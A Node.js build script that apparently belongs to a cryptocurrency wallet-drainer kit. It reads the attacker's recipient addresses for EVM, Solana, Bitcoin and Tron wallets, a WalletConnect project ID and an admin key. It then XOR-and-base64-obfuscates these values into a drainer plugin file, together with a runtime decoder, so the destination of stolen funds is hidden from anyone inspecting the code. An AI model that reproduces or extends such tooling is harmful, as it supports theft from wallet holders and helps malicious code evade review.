const fs = require("fs");
require("dotenv").config();

const FILE = "src/plugins/drainer/secrets.js";
const K = 0x5a;
const enc = (s) => Buffer.from([...Buffer.from(s)].map((b) => b ^ K)).toString("base64");
const dec = (b) => Buffer.from([...Buffer.from(b, "base64")].map((c) => c ^ K)).toString("utf8");

const KEYS = {
  EVM: "REACT_APP_EVM_RECIPIENT",
  SOL: "REACT_APP_SOL_RECIPIENT",
  BTC: "REACT_APP_BTC_RECIPIENT",
  TRX: "REACT_APP_TRX_RECIPIENT",
  WC: "REACT_APP_WC_PROJECT_ID",
  ADMIN: "REACT_APP_ADMIN_KEY",
};

const src = fs.existsSync(FILE) ? fs.readFileSync(FILE, "utf8") : "";

const read = (name, envKey) => {
  if (process.env[envKey]) return process.env[envKey];
  const m = new RegExp(`${name}\\s*:\\s*(?:d\\(\\s*"([^"]*)"\\s*\\)|"([^"]*)")`).exec(src);
  if (!m) return "";
  return m[1] !== undefined ? dec(m[1]) : m[2];
};

const vals = Object.entries(KEYS).map(([name, key]) => [name, read(name, key)]);

const body = vals.map(([name, v]) => `  ${name}: d("${enc(v)}"),`).join("\n");

fs.writeFileSync(
  FILE,
  `const K = ${K};
const d = (b) => {
  try { return atob(b).split("").map((c) => String.fromCharCode(c.charCodeAt(0) ^ K)).join(""); }
  catch { return ""; }
};

export const S = {
${body}
};
`,
);

const empty = vals.filter(([, v]) => !v).map(([n]) => n);
if (empty.length) console.warn("seal: EMPTY ->", empty.join(", "));
else console.log("sealed", vals.length, "values");
